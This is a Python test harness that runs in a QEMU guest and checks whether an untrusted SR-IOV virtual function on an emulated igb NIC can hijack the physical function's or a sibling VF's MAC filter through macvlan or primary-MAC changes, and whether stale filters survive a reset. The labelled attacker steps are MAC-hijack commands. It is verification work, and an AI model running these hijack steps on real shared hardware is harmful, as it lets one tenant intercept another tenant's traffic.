#!/usr/bin/env python3
# EXP-U41-ver independent igb VF MAC filter check (runs as PID 1's child in a QEMU guest).
# Topology: emulated 82576 (igb) PF with 2 VFs bound to igbvf in this guest; an external
# peer NIC (virtio-net) sits on the igb "wire" (QEMU UDP socket netdevs) and sends test
# frames, so every frame enters the igb through its wire-side L2 filter (RAR) like
# traffic from the LAN. Only standard tools are used: ip(8), ethtool(8), AF_PACKET.
import glob
import os
import select
import socket
import struct
import subprocess
import sys
import time

ETH_P_ALL = 0x0003
TEST_ETYPE = 0x88B5
PACKET_OUTGOING = 4
MODE = sys.argv[1] if len(sys.argv) > 1 else "full"
SEQ = [0]


def sh(cmd):
    p = subprocess.run(cmd, shell=True, stdout=subprocess.PIPE,
                       stderr=subprocess.STDOUT, text=True)
    out = p.stdout.rstrip()
    print("$ " + cmd + ("\n" + out if out else "") + "  [rc=%d]" % p.returncode, flush=True)
    return p.returncode, out


def mac_of(ifname):
    with open("/sys/class/net/%s/address" % ifname) as f:
        return f.read().strip()


def mac_bytes(mac):
    return bytes(int(x, 16) for x in mac.split(":"))


def netdev_of(bdf, timeout=10.0):
    d = "/sys/bus/pci/devices/%s/net" % bdf
    end = time.time() + timeout
    while time.time() < end:
        try:
            names = os.listdir(d)
            if names:
                return names[0]
        except OSError:
            pass
        time.sleep(0.1)
    return None


def pf_bdf():
    for path in glob.glob("/sys/bus/pci/drivers/igb/0000:*"):
        return os.path.basename(path)
    return None


def vf_bdfs(pf):
    res = []
    for i in range(8):
        link = "/sys/bus/pci/devices/%s/virtfn%d" % (pf, i)
        if os.path.islink(link):
            res.append(os.path.basename(os.readlink(link)))
    return res


def peer_if():
    for n in sorted(os.listdir("/sys/class/net")):
        drv = "/sys/class/net/%s/device/driver" % n
        if os.path.islink(drv) and os.path.basename(os.readlink(drv)) == "virtio_net":
            return n
    return None


def link_up(ifname):
    subprocess.run(["ip", "link", "set", ifname, "up"], check=False)


def dump_rar(pf, nvfs, tag):
    """Read RAL/RAH 0..15 from igb's ethtool register dump (igb_get_regs():
    regs_buff[179 + i] = RAL(i), regs_buff[195 + i] = RAH(i))."""
    raw = subprocess.run(["ethtool", "-d", pf, "raw", "on"],
                         stdout=subprocess.PIPE).stdout
    words = struct.unpack("<%dI" % (len(raw) // 4), raw[: len(raw) // 4 * 4])
    parts = []
    for i in range(16):
        lo, hi = words[179 + i], words[195 + i]
        if not hi & 0x80000000:
            continue
        mac = struct.pack("<IH", lo, hi & 0xFFFF)
        macs = ":".join("%02x" % b for b in mac)
        pool = (hi >> 18) & 0xFF
        owners = []
        for b in range(8):
            if pool & (1 << b):
                owners.append("pf" if b == nvfs else "vf%d" % b)
        parts.append("[%d]=%s->%s(RAH=0x%08x)" % (i, macs, "+".join(owners) or "none", hi))
    print("RAR %-22s %s" % (tag, " ".join(parts) if parts else "none"), flush=True)


def rx_socket(ifname):
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ALL))
    s.bind((ifname, 0))
    s.setblocking(False)
    return s


def probe(tag, tx_if, dst_mac, receivers):
    SEQ[0] += 1
    label = ("U41V-%s-%d" % (tag, SEQ[0])).encode()
    socks = {r: rx_socket(r) for r in receivers}
    tx = socket.socket(socket.AF_PACKET, socket.SOCK_RAW)
    tx.bind((tx_if, 0))
    frame = mac_bytes(dst_mac) + mac_bytes(mac_of(tx_if)) + struct.pack("!H", TEST_ETYPE) + label
    frame = frame.ljust(60, b"\0")
    for _ in range(3):
        tx.send(frame)
        time.sleep(0.05)
    tx.close()
    counts = {r: 0 for r in receivers}
    deadline = time.time() + 1.0
    while time.time() < deadline:
        ready, _, _ = select.select(list(socks.values()), [], [], 0.1)
        for r, s in socks.items():
            if s in ready:
                while True:
                    try:
                        data, addr = s.recvfrom(2048)
                    except BlockingIOError:
                        break
                    if addr[2] == PACKET_OUTGOING:
                        continue
                    if data[12:14] == struct.pack("!H", TEST_ETYPE) and data[14:14 + len(label)] == label:
                        counts[r] += 1
    for s in socks.values():
        s.close()
    print("PROBE %-24s dst=%s  %s" % (tag, dst_mac, "  ".join("%s=%d/3" % (k, v) for k, v in counts.items())), flush=True)
    return counts


def rebind_vf(bdf, ifname_old):
    with open("/sys/bus/pci/drivers/igbvf/unbind", "w") as f:
        f.write(bdf)
    time.sleep(0.3)
    with open("/sys/bus/pci/drivers/igbvf/bind", "w") as f:
        f.write(bdf)
    name = netdev_of(bdf)
    link_up(name)
    time.sleep(2.5)
    return name


def setup_vfs(pf, n=2):
    with open("/sys/bus/pci/devices/%s/sriov_numvfs" % pf, "w") as f:
        f.write("0")
    time.sleep(1)
    with open("/sys/bus/pci/devices/%s/sriov_numvfs" % pf, "w") as f:
        f.write(str(n))
    vfs = vf_bdfs(pf)
    names = [netdev_of(b) for b in vfs]
    for nme in names:
        link_up(nme)
    time.sleep(3)
    return vfs, names


def main():
    pf = pf_bdf()
    pfn = netdev_of(pf)
    peer = peer_if()
    link_up(pfn)
    link_up(peer)
    time.sleep(3)
    print("ENV mode=%s kernel=%s pf=%s(%s,%s) peer=%s(%s)" % (
        MODE, os.uname().release, pf, pfn, mac_of(pfn), peer, mac_of(peer)), flush=True)
    vfs, (vf0, vf1) = setup_vfs(pf)
    m_pf, m_vf0, m_vf1 = mac_of(pfn), mac_of(vf0), mac_of(vf1)
    print("ENV vf0=%s(%s,%s) vf1=%s(%s,%s)" % (vfs[0], vf0, m_vf0, vfs[1], vf1, m_vf1), flush=True)
    sh("ip link show %s | sed -n '1,2p;/vf /p'" % pfn)
    dump_rar(pfn, 2, "fresh")
    unused = "02:00:00:de:ad:01"

    print("\n=== T0 baseline (no attacker action) ===", flush=True)
    probe("T0-pf", peer, m_pf, [pfn, vf0])
    probe("T0-vf1", peer, m_vf1, [vf1, vf0])
    probe("T0-unused-mac", peer, unused, [pfn, vf0, vf1])

    print("\n=== T1 untrusted VF0 adds a secondary MAC filter equal to the PF MAC (macvlan) ===", flush=True)
    sh("ip link add link %s name hjpf address %s type macvlan && ip link set hjpf up" % (vf0, m_pf))
    time.sleep(1)
    dump_rar(pfn, 2, "after-hjpf")
    probe("T1-pf-after-hijack", peer, m_pf, [pfn, vf0])
    sh("ip link del hjpf")
    time.sleep(1)
    dump_rar(pfn, 2, "after-hjpf-deleted")
    probe("T1-pf-after-delete", peer, m_pf, [pfn, vf0])

    print("\n=== T2 untrusted VF0 adds a secondary MAC filter equal to sibling VF1's MAC ===", flush=True)
    sh("ip link add link %s name hjvf1 address %s type macvlan && ip link set hjvf1 up" % (vf0, m_vf1))
    time.sleep(1)
    dump_rar(pfn, 2, "after-hjvf1")
    probe("T2-vf1-after-hijack", peer, m_vf1, [vf1, vf0])
    sh("ip link del hjvf1")
    time.sleep(1)
    probe("T2-vf1-after-delete", peer, m_vf1, [vf1, vf0])

    print("\n=== T3 VF0 primary MAC set to the PF MAC, then to VF1's MAC (ip link set address) ===", flush=True)
    sh("ip link set %s address %s" % (vf0, m_pf))
    time.sleep(1)
    dump_rar(pfn, 2, "vf0-primary=pf")
    probe("T3-pf-vs-vf0primary", peer, m_pf, [pfn, vf0])
    sh("ip link set %s address %s" % (vf0, m_vf1))
    time.sleep(1)
    dump_rar(pfn, 2, "vf0-primary=vf1")
    probe("T3-vf1-vs-vf0primary", peer, m_vf1, [vf1, vf0])

    print("\n=== T4 fresh VFs: VF0 secondary filters, delete one, then VF0 FLR and rebind (new tenant) ===", flush=True)
    vfs, (vf0, vf1) = setup_vfs(pf)
    dump_rar(pfn, 2, "fresh-T4")
    mv1, mv2 = "02:41:aa:00:00:11", "02:41:aa:00:00:12"
    sh("ip link add link %s name mv1 address %s type macvlan && ip link set mv1 up" % (vf0, mv1))
    sh("ip link add link %s name mv2 address %s type macvlan && ip link set mv2 up" % (vf0, mv2))
    time.sleep(1)
    dump_rar(pfn, 2, "mv1+mv2")
    probe("T4-mv1-active", peer, mv1, [vf0])
    sh("ip link del mv2")
    time.sleep(1)
    dump_rar(pfn, 2, "mv2-deleted")
    probe("T4-mv2-after-delete", peer, mv2, [vf0])
    with open("/sys/bus/pci/drivers/igbvf/unbind", "w") as f:
        f.write(vfs[0])
    time.sleep(0.5)
    dump_rar(pfn, 2, "vf0-unbound")
    sh("cat /sys/bus/pci/devices/%s/reset_method" % vfs[0])
    try:
        with open("/sys/bus/pci/devices/%s/reset" % vfs[0], "w") as f:
            f.write("1")
        print("ENV vf0 reset written: ok", flush=True)
    except OSError as err:
        print("ENV vf0 reset failed: %s" % err, flush=True)
    time.sleep(1)
    dump_rar(pfn, 2, "vf0-after-FLR")
    with open("/sys/bus/pci/drivers/igbvf/bind", "w") as f:
        f.write(vfs[0])
    vf0 = netdev_of(vfs[0])
    link_up(vf0)
    time.sleep(3)
    print("ENV new tenant on vf0: %s(%s)" % (vf0, mac_of(vf0)), flush=True)
    dump_rar(pfn, 2, "vf0-rebound")
    probe("T4-newtenant-own-mac", peer, mac_of(vf0), [vf0])
    probe("T4-newtenant-old-mv1", peer, mv1, [vf0])
    probe("T4-newtenant-old-mv2", peer, mv2, [vf0])

    print("\n=== T5 admin-assigned VF0 MAC (ip link set PF vf 0 mac ...), then the same hijack ===", flush=True)
    vfs, (vf0, vf1) = setup_vfs(pf)
    sh("ip link set %s vf 0 mac 02:00:00:00:00:10" % pfn)
    vf0 = rebind_vf(vfs[0], vf0)
    sh("ip link show %s | sed -n '/vf 0/p'" % pfn)
    print("ENV vf0 after admin MAC: %s(%s)" % (vf0, mac_of(vf0)), flush=True)
    sh("ip link add link %s name hjpf2 address %s type macvlan && ip link set hjpf2 up" % (vf0, m_pf))
    time.sleep(1)
    dump_rar(pfn, 2, "admin-mac+hjpf2")
    probe("T5-pf-admin-mac", peer, m_pf, [pfn, vf0])
    sh("ip link set %s address %s" % (vf0, m_pf))
    probe("T5-pf-admin-mac-primary", peer, m_pf, [pfn, vf0])
    print("IGB_U41VER_COMPLETE", flush=True)


if __name__ == "__main__":
    main()
